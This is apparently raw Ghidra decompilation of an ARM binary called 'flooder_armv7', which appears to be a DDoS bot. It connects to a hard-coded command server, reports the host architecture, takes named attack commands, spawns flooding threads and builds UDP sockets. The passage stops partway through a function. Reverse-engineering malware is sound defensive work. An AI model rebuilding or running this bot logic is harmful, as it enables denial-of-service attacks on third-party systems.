/*
 * Decompilato con Ghidra 11.4.3
 * Programma: flooder_armv7
 * Architettura: ARM:LE:32:v8
 * Filtro funzioni: .*
 */

// ---- _init @ 00010fb0 ----

int _init(EVP_PKEY_CTX *ctx)

{
  int iVar1;
  
  iVar1 = call_weak_fn();
  return iVar1;
}

// ---- signal @ 00010fd0 ----
__sighandler_t signal(int __sig,__sighandler_t __handler)

{
  __sighandler_t p_Var1;
  
  p_Var1 = (__sighandler_t)(*(code *)PTR_signal_0003000c)(__sig);
  return p_Var1;
}

// ---- pthread_mutex_lock @ 00010fdc ----
int pthread_mutex_lock(pthread_mutex_t *__mutex)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pthread_mutex_lock_00030010)(__mutex);
  return iVar1;
}

// ---- rand @ 00010fe8 ----
int rand(void)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_rand_00030014)();
  return iVar1;
}

// ---- getpid @ 00010ff4 ----
__pid_t getpid(void)

{
  __pid_t _Var1;
  
  _Var1 = (*(code *)PTR_getpid_00030018)();
  return _Var1;
}

// ---- __fcntl_time64 @ 00011000 ----

void __fcntl_time64(void)

{
  (*(code *)PTR___fcntl_time64_0003001c)();
  return;
}

// ---- curl_multi_poll @ 0001100c ----

void curl_multi_poll(void)

{
  (*(code *)PTR_curl_multi_poll_00030020)();
  return;
}

// ---- curl_global_init @ 00011018 ----

void curl_global_init(void)

{
  (*(code *)PTR_curl_global_init_00030024)();
  return;
}

// ---- free @ 00011024 ----
void free(void *__ptr)

{
  (*(code *)PTR_free_00030028)(__ptr);
  return;
}

// ---- inet_pton @ 00011030 ----
int inet_pton(int __af,char *__cp,void *__buf)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_inet_pton_0003002c)(__af);
  return iVar1;
}

// ---- curl_slist_free_all @ 0001103c ----

void curl_slist_free_all(void)

{
  (*(code *)PTR_curl_slist_free_all_00030030)();
  return;
}

// ---- __select64 @ 00011048 ----

void __select64(void)

{
  (*(code *)PTR___select64_00030034)();
  return;
}

// ---- curl_multi_remove_handle @ 00011054 ----

void curl_multi_remove_handle(void)

{
  (*(code *)PTR_curl_multi_remove_handle_00030038)();
  return;
}

// ---- __setsockopt64 @ 00011060 ----

void __setsockopt64(void)

{
  (*(code *)PTR___setsockopt64_0003003c)();
  return;
}

// ---- curl_global_cleanup @ 0001106c ----

void curl_global_cleanup(void)

{
  (*(code *)PTR_curl_global_cleanup_00030040)();
  return;
}

// ---- strncmp @ 00011078 ----
int strncmp(char *__s1,char *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strncmp_00030044)(__s1);
  return iVar1;
}

// ---- uname @ 00011084 ----
int uname(utsname *__name)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_uname_00030048)(__name);
  return iVar1;
}

// ---- puts @ 00011090 ----
int puts(char *__s)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_puts_0003004c)(__s);
  return iVar1;
}

// ---- rand_r @ 0001109c ----
int rand_r(uint *__seed)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_rand_r_00030050)(__seed);
  return iVar1;
}

// ---- sendto @ 000110a8 ----
ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_sendto_00030054)(__fd);
  return sVar1;
}

// ---- __getsockopt64 @ 000110b4 ----

void __getsockopt64(void)

{
  (*(code *)PTR___getsockopt64_00030058)();
  return;
}

// ---- setrlimit64 @ 000110c0 ----
int setrlimit64(__rlimit_resource_t __resource,rlimit64 *__rlimits)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_setrlimit64_0003005c)(__resource);
  return iVar1;
}

// ---- memset @ 000110cc ----
void * memset(void *__s,int __c,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memset_00030060)(__s);
  return pvVar1;
}

// ---- pthread_self @ 000110d8 ----
pthread_t pthread_self(void)

{
  pthread_t pVar1;
  
  pVar1 = (*(code *)PTR_pthread_self_00030064)();
  return pVar1;
}

// ---- srandom @ 000110e4 ----
void srandom(uint __seed)

{
  (*(code *)PTR_srandom_00030068)(__seed);
  return;
}

// ---- pthread_detach @ 000110f0 ----
int pthread_detach(pthread_t __th)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pthread_detach_0003006c)(__th);
  return iVar1;
}

// ---- recv @ 000110fc ----
ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_recv_00030070)(__fd);
  return sVar1;
}

// ---- __libc_start_main @ 00011108 ----

void __libc_start_main(void)

{
  (*(code *)PTR___libc_start_main_00030074)();
  return;
}

// ---- __clock_gettime64 @ 00011114 ----

void __clock_gettime64(void)

{
  (*(code *)PTR___clock_gettime64_00030078)();
  return;
}

// ---- snprintf @ 00011120 ----
int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_snprintf_0003007c)(__s);
  return iVar1;
}

// ---- close @ 0001112c ----
int close(int __fd)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_close_00030080)(__fd);
  return iVar1;
}

// ---- curl_multi_perform @ 00011138 ----

void curl_multi_perform(void)

{
  (*(code *)PTR_curl_multi_perform_00030084)();
  return;
}

// ---- read @ 00011144 ----
ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_read_00030088)(__fd);
  return sVar1;
}

// ---- abort @ 00011150 ----
void abort(void)

{
  (*(code *)PTR_abort_0003008c)();
  return;
}

// ---- __ctype_toupper_loc @ 0001115c ----
__int32_t ** __ctype_toupper_loc(void)

{
  __int32_t **pp_Var1;
  
  pp_Var1 = (__int32_t **)(*(code *)PTR___ctype_toupper_loc_00030090)();
  return pp_Var1;
}

// ---- memmove @ 00011168 ----
void * memmove(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memmove_00030094)(__dest);
  return pvVar1;
}

// ---- __time64 @ 00011174 ----

void __time64(void)

{
  (*(code *)PTR___time64_00030098)();
  return;
}

// ---- gethostbyname @ 00011180 ----
hostent * gethostbyname(char *__name)

{
  hostent *phVar1;
  
  phVar1 = (hostent *)(*(code *)PTR_gethostbyname_0003009c)(__name);
  return phVar1;
}

// ---- pthread_join @ 0001118c ----
int pthread_join(pthread_t __th,void **__thread_return)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pthread_join_000300a0)(__th);
  return iVar1;
}

// ---- open64 @ 00011198 ----
int open64(char *__file,int __oflag,...)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_open64_000300a4)(__file);
  return iVar1;
}

// ---- socket @ 000111a4 ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_socket_000300a8)(__domain);
  return iVar1;
}

// ---- curl_easy_setopt @ 000111b0 ----

void curl_easy_setopt(void)

{
  (*(code *)PTR_curl_easy_setopt_000300ac)();
  return;
}

// ---- strstr @ 000111bc ----
char * strstr(char *__haystack,char *__needle)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strstr_000300b0)(__haystack);
  return pcVar1;
}

// ---- curl_easy_cleanup @ 000111c8 ----

void curl_easy_cleanup(void)

{
  (*(code *)PTR_curl_easy_cleanup_000300b4)();
  return;
}

// ---- curl_slist_append @ 000111d4 ----

void curl_slist_append(void)

{
  (*(code *)PTR_curl_slist_append_000300b8)();
  return;
}

// ---- strncasecmp @ 000111e0 ----
int strncasecmp(char *__s1,char *__s2,size_t __n)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strncasecmp_000300bc)(__s1);
  return iVar1;
}

// ---- curl_easy_init @ 000111ec ----

void curl_easy_init(void)

{
  (*(code *)PTR_curl_easy_init_000300c0)();
  return;
}

// ---- sleep @ 000111f8 ----
uint sleep(uint __seconds)

{
  uint uVar1;
  
  uVar1 = (*(code *)PTR_sleep_000300c4)(__seconds);
  return uVar1;
}

// ---- __nanosleep64 @ 00011204 ----

void __nanosleep64(void)

{
  (*(code *)PTR___nanosleep64_000300c8)();
  return;
}

// ---- raise @ 00011210 ----
int raise(int __sig)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_raise_000300cc)(__sig);
  return iVar1;
}

// ---- connect @ 0001121c ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_connect_000300d0)(__fd);
  return iVar1;
}

// ---- sysconf @ 00011228 ----
long sysconf(int __name)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_sysconf_000300d4)(__name);
  return lVar1;
}

// ---- calloc @ 00011234 ----
void * calloc(size_t __nmemb,size_t __size)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_calloc_000300d8)(__nmemb);
  return pvVar1;
}

// ---- memcpy @ 00011240 ----
void * memcpy(void *__dest,void *__src,size_t __n)

{
  void *pvVar1;
  
  pvVar1 = (void *)(*(code *)PTR_memcpy_000300dc)(__dest);
  return pvVar1;
}

// ---- strlen @ 0001124c ----
size_t strlen(char *__s)

{
  size_t sVar1;
  
  sVar1 = (*(code *)PTR_strlen_000300e0)(__s);
  return sVar1;
}

// ---- curl_multi_setopt @ 00011258 ----

void curl_multi_setopt(void)

{
  (*(code *)PTR_curl_multi_setopt_000300e4)();
  return;
}

// ---- curl_multi_init @ 00011264 ----

void curl_multi_init(void)

{
  (*(code *)PTR_curl_multi_init_000300e8)();
  return;
}

// ---- curl_multi_cleanup @ 00011270 ----

void curl_multi_cleanup(void)

{
  (*(code *)PTR_curl_multi_cleanup_000300ec)();
  return;
}

// ---- random @ 0001127c ----
long random(void)

{
  long lVar1;
  
  lVar1 = (*(code *)PTR_random_000300f0)();
  return lVar1;
}

// ---- _exit @ 00011288 ----
void _exit(int __status)

{
  (*(code *)PTR__exit_000300f4)(__status);
  return;
}

// ---- strcmp @ 00011294 ----
int strcmp(char *__s1,char *__s2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_strcmp_000300f8)(__s1);
  return iVar1;
}

// ---- curl_multi_info_read @ 000112a0 ----

void curl_multi_info_read(void)

{
  (*(code *)PTR_curl_multi_info_read_000300fc)();
  return;
}

// ---- strtok_r @ 000112ac ----
char * strtok_r(char *__s,char *__delim,char **__save_ptr)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strtok_r_00030100)(__s);
  return pcVar1;
}

// ---- send @ 000112b8 ----
ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = (*(code *)PTR_send_00030104)(__fd);
  return sVar1;
}

// ---- fflush @ 000112c4 ----
int fflush(FILE *__stream)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_fflush_00030108)(__stream);
  return iVar1;
}

// ---- pthread_create @ 000112d0 ----
int pthread_create(pthread_t *__newthread,pthread_attr_t *__attr,__start_routine *__start_routine,
                  void *__arg)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pthread_create_0003010c)(__newthread);
  return iVar1;
}

// ---- curl_multi_add_handle @ 000112dc ----

void curl_multi_add_handle(void)

{
  (*(code *)PTR_curl_multi_add_handle_00030110)();
  return;
}

// ---- srand @ 000112f4 ----
void srand(uint __seed)

{
  (*(code *)PTR_srand_00030118)(__seed);
  return;
}

// ---- strchr @ 00011300 ----
char * strchr(char *__s,int __c)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strchr_0003011c)(__s);
  return pcVar1;
}

// ---- __cxa_finalize @ 0001130c ----

void __cxa_finalize(void)

{
  (*(code *)PTR___cxa_finalize_00030120)();
  return;
}

// ---- pthread_mutex_unlock @ 00011318 ----
int pthread_mutex_unlock(pthread_mutex_t *__mutex)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_pthread_mutex_unlock_00030124)(__mutex);
  return iVar1;
}

// ---- strdup @ 00011324 ----
char * strdup(char *__s)

{
  char *pcVar1;
  
  pcVar1 = (char *)(*(code *)PTR_strdup_00030128)(__s);
  return pcVar1;
}

// ---- __isoc23_strtol @ 00011330 ----

void __isoc23_strtol(void)

{
  (*(code *)PTR___isoc23_strtol_0003012c)();
  return;
}

// ---- main @ 00011340 ----

undefined4 main(void)

{
  uint uVar1;
  uint uVar2;
  __sighandler_t __handler;
  
  __handler = (__sighandler_t)(DAT_00011378 + 0x1134a);
  signal(2,__handler);
  signal(0xf,__handler);
  signal(0xd,(__sighandler_t)0x1);
  uVar1 = __time64(0);
  uVar2 = getpid();
  srand(uVar2 ^ uVar1);
  connect_loop();
  return 0;
}

// ---- _start @ 0001137c ----

void _start(undefined4 param_1)

{
  undefined4 in_stack_00000000;
  
  __libc_start_main(*(undefined4 *)((int)&DAT_000113a8 + DAT_000113ac + DAT_000113a8),
                    in_stack_00000000,&stack0x00000004,0,0,param_1);
  abort();
}

// ---- call_weak_fn @ 000113b0 ----

void call_weak_fn(void)

{
  if (*(int *)(DAT_000113cc + 0x113c0 + DAT_000113d0) == 0) {
    return;
  }
  (*(code *)PTR___gmon_start___00030114)();
  return;
}

// ---- deregister_tm_clones @ 000113d4 ----

void deregister_tm_clones(void)

{
  code *pcVar1;
  
  if ((DAT_000113f4 + 0x113e0 != DAT_000113f0 + 0x113de) &&
     (pcVar1 = *(code **)(DAT_000113f8 + 0x113e2 + DAT_000113fc), pcVar1 != (code *)0x0)) {
    (*pcVar1)();
    return;
  }
  return;
}

// ---- register_tm_clones @ 00011400 ----

void register_tm_clones(void)

{
  int iVar1;
  code *pcVar2;
  
  iVar1 = (DAT_00011428 + 0x1140c) - (DAT_00011424 + 0x11408);
  if (((iVar1 >> 2) - (iVar1 >> 0x1f) >> 1 != 0) &&
     (pcVar2 = *(code **)(DAT_0001142c + 0x11410 + DAT_00011430), pcVar2 != (code *)0x0)) {
    (*pcVar2)();
    return;
  }
  return;
}

// ---- __do_global_dtors_aux @ 00011434 ----

void __do_global_dtors_aux(void)

{
  if (*(char *)(DAT_00011460 + 0x1143e) == '\0') {
    if (*(int *)(DAT_00011464 + 0x11440 + DAT_00011468) != 0) {
      __cxa_finalize(*(undefined4 *)(DAT_0001146c + 0x1144e));
    }
    deregister_tm_clones();
    *(undefined1 *)(DAT_00011470 + 0x1145e) = 1;
  }
  return;
}

// ---- frame_dummy @ 00011474 ----

void frame_dummy(void)

{
  int iVar1;
  code *pcVar2;
  
  iVar1 = (DAT_00011428 + 0x1140c) - (DAT_00011424 + 0x11408);
  if (((iVar1 >> 2) - (iVar1 >> 0x1f) >> 1 != 0) &&
     (pcVar2 = *(code **)(DAT_0001142c + 0x11410 + DAT_00011430), pcVar2 != (code *)0x0)) {
    (*pcVar2)();
    return;
  }
  return;
}

// ---- sig_handler @ 00011478 ----

void sig_handler(void)

{
  int iVar1;
  int *piVar2;
  int iVar3;
  int *piVar4;
  
  iVar1 = DAT_000114b4;
  pthread_mutex_lock((pthread_mutex_t *)(DAT_000114b4 + 0x11480));
  iVar3 = *(int *)(iVar1 + 0x11498);
  if (0 < iVar3) {
    piVar2 = (int *)(iVar1 + 0x11498);
    piVar4 = piVar2 + iVar3;
    do {
      piVar2 = piVar2 + 1;
      if (*piVar2 != 0) {
        *(undefined4 *)(*piVar2 + 0x38) = 1;
      }
    } while (piVar2 != piVar4);
  }
  pthread_mutex_unlock((pthread_mutex_t *)(DAT_000114b8 + 0x114a6));
  *(undefined4 *)(DAT_000114bc + 0x114b0) = 0;
  _exit(0);
}

// ---- job_thread @ 000114c0 ----

undefined4 job_thread(int param_1)

{
  registry_dispatch(param_1,param_1 + 0x20);
  *(undefined4 *)(param_1 + 0x38) = 1;
  *(undefined4 *)(param_1 + 0x3c) = 1;
  return 0;
}

// ---- connect_loop @ 000114d8 ----
void connect_loop(void)

{
  char cVar1;
  size_t sVar2;
  int iVar3;
  int iVar4;
  size_t __n;
  utsname *puVar5;
  char *pcVar6;
  int iVar7;
  utsname *puVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  size_t sVar14;
  char *pcVar15;
  int *piVar16;
  pthread_mutex_t *__mutex;
  char *__s2;
  char *__s2_00;
  void *local_3180;
  undefined4 local_317c;
  undefined4 local_3178;
  void *local_3174;
  void *local_3170;
  undefined4 local_316c;
  undefined1 auStack_3168 [32];
  undefined4 local_3148;
  undefined4 uStack_3144;
  char acStack_30c8 [160];
  undefined1 auStack_3028 [4096];
  utsname local_2028 [21];
  
  iVar9 = DAT_00011910 + 0x114ea;
  iVar3 = uname(local_2028);
  if (iVar3 == 0) {
    snprintf((char *)&local_3148,0x80,(char *)(DAT_00011914 + 0x1150c),local_2028[0].machine);
  }
  else {
    local_3148 = *(undefined4 *)(DAT_00011974 + 0x118ec);
    uStack_3144 = *(undefined4 *)(DAT_00011974 + 0x118f0);
  }
  iVar3 = DAT_0001191c;
  iVar10 = *(int *)(DAT_00011918 + 0x11518);
  do {
    if (iVar10 == 0) {
      return;
    }
    iVar10 = socket(2,1,0);
    if (iVar10 < 0) {
LAB_000118dc:
      sleep(5);
    }
    else {
      sVar14 = 0;
      local_2028[0].sysname[0] = '\x02';
      local_2028[0].sysname[1] = '\0';
      local_2028[0].sysname[2] = '\x16';
      local_2028[0].sysname[3] = '}';
      local_2028[0].sysname[4] = '\0';
      local_2028[0].sysname[5] = '\0';
      local_2028[0].sysname[6] = '\0';
      local_2028[0].sysname[7] = '\0';
      local_2028[0].sysname[8] = '\0';
      local_2028[0].sysname[9] = '\0';
      local_2028[0].sysname[10] = '\0';
      local_2028[0].sysname[0xb] = '\0';
      local_2028[0].sysname[0xc] = '\0';
      local_2028[0].sysname[0xd] = '\0';
      local_2028[0].sysname[0xe] = '\0';
      local_2028[0].sysname[0xf] = '\0';
      iVar4 = inet_pton(2,(char *)(DAT_00011920 + 71000),local_2028[0].sysname + 4);
      if ((iVar4 != 1) || (iVar4 = connect(iVar10,(sockaddr *)local_2028,0x10), iVar4 < 0)) {
        close(iVar10);
        goto LAB_000118dc;
      }
      iVar4 = snprintf(acStack_30c8,0xa0,(char *)(DAT_00011924 + 0x11586),&local_3148);
      send_all_fd(iVar10,acStack_30c8,iVar4);
      puts((char *)(DAT_00011928 + 0x1159a));
      fflush((FILE *)**(undefined4 **)(iVar9 + DAT_0001192c));
      if (*(int *)(DAT_00011930 + 0x115ae) != 0) {
        __s2 = (char *)(DAT_00011934 + 0x115be);
        do {
          __n = recv(iVar10,auStack_3028,0xfff,0);
          if ((int)__n < 1) break;
          auStack_3028[__n] = 0;
          puVar5 = local_2028;
          sVar2 = __n;
          if (__n + sVar14 < 0x2000) {
            puVar5 = (utsname *)(local_2028[0].sysname + sVar14);
            sVar2 = __n + sVar14;
          }
          memcpy(puVar5,auStack_3028,__n);
          local_2028[0].sysname[sVar2] = '\0';
          pcVar6 = strchr(local_2028[0].sysname,10);
          puVar5 = local_2028;
          if (pcVar6 != (char *)0x0) {
LAB_0001160c:
            *pcVar6 = '\0';
            if (puVar5->sysname[0] == '\t' || puVar5->sysname[0] == ' ') {
              do {
                puVar5 = (utsname *)(puVar5->sysname + 1);
              } while (puVar5->sysname[0] == '\t' || puVar5->sysname[0] == ' ');
            }
            sVar14 = strlen(puVar5->sysname);
            if (sVar14 != 0) {
              puVar8 = (utsname *)(puVar5->sysname + sVar14);
              do {
                puVar8 = (utsname *)(puVar8[0xffffffff].domainname + 0x40);
                sVar14 = sVar14 - 1;
                uVar11 = (byte)puVar8->sysname[0] - 10 & 0xff;
                if ((0x16 < uVar11) || (-1 < (int)((0x400009U >> uVar11) << 0x1f))) {
                  iVar4 = strcmp(puVar5->sysname,__s2);
                  if ((iVar4 != 0) &&
                     (iVar4 = strcmp(puVar5->sysname,(char *)(DAT_00011944 + 0x116c0)), iVar4 != 0))
                  {
                    pcVar15 = (char *)(DAT_00011948 + 0x116d0);
                    iVar7 = strncmp(puVar5->sysname,pcVar15,4);
                    iVar4 = DAT_00011958;
                    if (iVar7 != 0) {
                      pthread_mutex_lock((pthread_mutex_t *)(DAT_00011958 + 0x11762));
                      iVar7 = *(int *)(iVar4 + 0x1177a);
                      if (0 < iVar7) {
                        piVar13 = (int *)(iVar4 + 0x1177a);
                        iVar4 = 0;
                        piVar16 = piVar13 + iVar7;
                        goto LAB_00011784;
                      }
                      iVar4 = 0;
                      goto LAB_000117b6;
                    }
                    iVar4 = strncmp(puVar5->sysname,(char *)(DAT_0001194c + 0x116e2),8);
                    if ((iVar4 == 0) || (iVar4 = strcmp(puVar5->sysname,pcVar15), iVar4 == 0)) {
                      iVar4 = DAT_00011968;
                      pthread_mutex_lock((pthread_mutex_t *)(DAT_00011968 + 0x11872));
                      iVar7 = *(int *)(iVar4 + 0x1188a);
                      if (0 < iVar7) {
                        piVar13 = (int *)(iVar4 + 0x1188a);
                        piVar16 = piVar13 + iVar7;
                        do {
                          piVar13 = piVar13 + 1;
                          if (*piVar13 != 0) {
                            *(undefined4 *)(*piVar13 + 0x38) = 1;
                          }
                        } while (piVar16 != piVar13);
                      }
                      pthread_mutex_unlock((pthread_mutex_t *)(DAT_0001196c + 0x1189c));
                      *(undefined4 *)(DAT_00011970 + 0x118a6) = 0;
                    }
                    else {
                      pcVar15 = strchr(puVar5->sysname,0x20);
                      iVar4 = DAT_00011950;
                      if (pcVar15 != (char *)0x0) {
                        __s2_00 = pcVar15 + 1;
                        cVar1 = pcVar15[1];
                        while (cVar1 == ' ') {
                          __s2_00 = __s2_00 + 1;
                          cVar1 = *__s2_00;
                        }
                        pthread_mutex_lock((pthread_mutex_t *)(DAT_00011950 + 0x1171c));
                        iVar7 = *(int *)(iVar4 + 0x11734);
                        if (0 < iVar7) {
                          piVar13 = (int *)(iVar4 + 0x11734);
                          piVar16 = piVar13 + iVar7;
                          do {
                            piVar13 = piVar13 + 1;
                            iVar4 = *piVar13;
                            if (((iVar4 != 0) && (*(char **)(iVar4 + 0x2c) != (char *)0x0)) &&
                               (iVar7 = strcmp(*(char **)(iVar4 + 0x2c),__s2_00), iVar7 == 0)) {
                              *(undefined4 *)(iVar4 + 0x38) = 1;
                            }
                          } while (piVar16 != piVar13);
                        }
                        pthread_mutex_unlock((pthread_mutex_t *)(DAT_00011954 + 0x11758));
                      }
                    }
                  }
                  break;
                }
                puVar8->sysname[0] = 0;
              } while (sVar14 != 0);
            }
            goto LAB_00011650;
          }
LAB_0001165e:
          sVar14 = strlen(puVar5->sysname);
          memmove(local_2028,puVar5,sVar14);
          iVar4 = DAT_00011938;
          local_2028[0].sysname[sVar14] = (char)pcVar6;
        } while (*(int *)(iVar4 + 0x1167e) != 0);
      }
      close(iVar10);
      if (*(int *)(DAT_0001193c + 0x11690) != 0) goto LAB_000118dc;
    }
    iVar10 = *(int *)(DAT_00011940 + 0x1169c);
  } while( true );
LAB_00011784:
  do {
    piVar13 = piVar13 + 1;
    iVar12 = *piVar13;
    iVar7 = iVar4 * 4;
    if (iVar12 != 0) {
      if (*(int *)(iVar12 + 0x3c) != 0) {
        free(*(void **)(iVar12 + 0x20));
        free(*(void **)(*piVar13 + 0x2c));
        free(*(void **)(*piVar13 + 0x30));
        free((void *)*piVar13);
        if (piVar13 == piVar16) break;
        goto LAB_00011784;
      }
      iVar4 = iVar4 + 1;
      *(int *)(iVar3 + iVar7 + 0x1154a) = iVar12;
    }
  } while (piVar13 != piVar16);
LAB_000117b6:
  iVar7 = DAT_0001195c;
  __mutex = (pthread_mutex_t *)(DAT_0001195c + 0x117be);
  *(int *)(DAT_0001195c + 0x117d6) = iVar4;
  pthread_mutex_unlock(__mutex);
  local_3180 = (void *)0x0;
  local_317c = 0;
  local_3178 = 0;
  local_3174 = (void *)0x0;
  local_3170 = (void *)0x0;
  local_316c = 0;
  iVar4 = args_parse(puVar5,&local_3180,auStack_3168,0x20);
  if (iVar4 == 0) {
    pcVar15 = (char *)calloc(1,0x44);
    if (pcVar15 == (char *)0x0) {
      free(local_3170);
      free(local_3180);
      free(local_3174);
    }
    else {
      snprintf(pcVar15,0x20,(char *)(DAT_00011960 + 0x11808),auStack_3168);
      *(char **)(pcVar15 + 0x34) = pcVar15 + 0x38;
      pcVar15[0x38] = '\0';
      pcVar15[0x39] = '\0';
      pcVar15[0x3a] = '\0';
      pcVar15[0x3b] = '\0';
      pcVar15[0x3c] = '\0';
      pcVar15[0x3d] = '\0';
      pcVar15[0x3e] = '\0';
      pcVar15[0x3f] = '\0';
      *(void **)(pcVar15 + 0x20) = local_3180;
      *(undefined4 *)(pcVar15 + 0x28) = local_3178;
      *(undefined4 *)(pcVar15 + 0x24) = local_317c;
      *(void **)(pcVar15 + 0x30) = local_3170;
      *(void **)(pcVar15 + 0x2c) = local_3174;
      pthread_mutex_lock(__mutex);
      iVar4 = *(int *)(iVar7 + 0x117d6);
      if (iVar4 < 0x100) {
        *(int *)(iVar7 + 0x117d6) = iVar4 + 1;
        *(char **)((int)__mutex + iVar4 * 4 + 0x1c) = pcVar15;
        pthread_mutex_unlock(__mutex);
        pthread_create((pthread_t *)(pcVar15 + 0x40),(pthread_attr_t *)0x0,
                       (__start_routine *)(DAT_00011964 + 0x11860),pcVar15);
        pthread_detach(*(pthread_t *)(pcVar15 + 0x40));
      }
      else {
        free(local_3180);
        free(local_3174);
        free(local_3170);
        free(pcVar15);
        pthread_mutex_unlock(__mutex);
      }
    }
  }
LAB_00011650:
  puVar5 = (utsname *)(pcVar6 + 1);
  pcVar6 = strchr((char *)puVar5,10);
  if (pcVar6 == (char *)0x0) goto LAB_0001165e;
  goto LAB_0001160c;
}

// ---- sys_cpu_count @ 00011978 ----

int sys_cpu_count(void)

{
  int iVar1;
  
  iVar1 = sysconf(0x54);
  if (0x3f < iVar1) {
    iVar1 = 0x40;
  }
  if (iVar1 < 1) {
    iVar1 = 1;
  }
  return iVar1;
}

// ---- workers_for @ 00011990 ----

int workers_for(int param_1)

{
  int iVar1;
  
  iVar1 = sysconf(0x54);
  if (0x3f < iVar1) {
    iVar1 = 0x40;
  }
  if (iVar1 < 2) {
    iVar1 = 2;
  }
  if (param_1 <= iVar1) {
    iVar1 = param_1;
  }
  return iVar1;
}

// ---- fill_random @ 000119b0 ----

void fill_random(int param_1,uint param_2)

{
  ssize_t sVar1;
  int iVar2;
  int iVar3;
  undefined1 *puVar4;
  uint uVar5;
  int iVar6;
  undefined4 in_cr0;
  undefined4 in_cr13;
  
  iVar2 = DAT_00011a14;
  iVar6 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  if (*(int *)(DAT_00011a14 + iVar6) < 0) {
    iVar3 = open64((char *)(DAT_00011a18 + 0x11a04),0);
    *(int *)(iVar2 + iVar6) = iVar3;
    if (iVar3 < 0) {
      if (param_2 == 0) {
        return;
      }
      goto LAB_000119e6;
    }
  }
  uVar5 = 0;
  if (param_2 == 0) {
    return;
  }
  do {
    sVar1 = read(*(int *)(iVar2 + iVar6),(void *)(param_1 + uVar5),param_2 - uVar5);
    if (sVar1 < 1) break;
    uVar5 = uVar5 + sVar1;
  } while (uVar5 < param_2);
  if (param_2 == uVar5) {
    return;
  }
LAB_000119e6:
  puVar4 = (undefined1 *)(param_1 + -1);
  do {
    iVar2 = rand();
    puVar4 = puVar4 + 1;
    *puVar4 = (char)iVar2;
  } while (puVar4 != (undefined1 *)(param_2 + param_1 + -1));
  return;
}

// ---- now_ms @ 00011a1c ----

longlong now_ms(void)

{
  longlong lVar1;
  uint local_20;
  int iStack_1c;
  int local_18;
  
  __clock_gettime64(1,&local_20);
  lVar1 = __aeabi_uldivmod(local_18,local_18 >> 0x1f,1000000,0);
  return lVar1 + CONCAT44(((iStack_1c << 5 | local_20 >> 0x1b) * 4 + iStack_1c * -3 +
                           (uint)(local_20 * 0x20 < local_20) * -4 +
                           (uint)CARRY4(local_20 * 0x1f,local_20 * 0x1f) * 2 +
                           (uint)CARRY4(local_20 * 0x3e,local_20 * 0x3e) +
                          (uint)CARRY4(local_20 * 0x7c,local_20)) * 8 | local_20 * 0x7d >> 0x1d,
                          local_20 * 1000);
}

// ---- safe_pause_us @ 00011a6c ----

void safe_pause_us(int param_1)

{
  int local_18;
  int local_14;
  int local_10;
  undefined4 local_c;
  
  local_18 = param_1 / 1000000;
  local_14 = local_18 >> 0x1f;
  local_c = 0;
  local_10 = (param_1 % 1000000) * 1000;
  __nanosleep64(&local_18);
  return;
}

// ---- sleep_rand_ms @ 00011ab0 ----

void sleep_rand_ms(int param_1,int param_2)

{
  int iVar1;
  int extraout_r1;
  int local_20;
  int local_1c;
  int local_18;
  undefined4 local_14;
  
  if (param_1 < param_2) {
    iVar1 = rand();
    __aeabi_idivmod(iVar1,param_2 - param_1);
    iVar1 = (extraout_r1 + param_1) * 1000;
    local_20 = iVar1 / 1000000;
    local_1c = local_20 >> 0x1f;
    local_18 = (iVar1 % 1000000) * 1000;
    local_14 = 0;
    __nanosleep64(&local_20);
    return;
  }
  local_14 = 0;
  local_20 = (param_1 * 1000) / 1000000;
  local_1c = local_20 >> 0x1f;
  local_18 = ((param_1 * 1000) % 1000000) * 1000;
  __nanosleep64(&local_20);
  return;
}

// ---- udp_socket_to @ 00011b48 ----

int udp_socket_to(char *param_1,uint param_2,undefined2 *param_3)

{
  int __fd;
  int iVar1;
  hostent *phVar2;
  undefined4 local_1c [2];
  
  __fd = socket(2,2,0);
  if (-1 < __fd) {
    local_1c[0] = 0x80000;
    __setsockopt64(__fd,1,7,local_1c,4);
    param_3[1] = (ushort)((param_2 & 0xff) << 8) | (ushort)(param_2 >> 8) & 0xff;
    *(undefined4 *)(param_3 + 2) = 0;
    *(undefined4 *)(param_3 + 4) = 0;
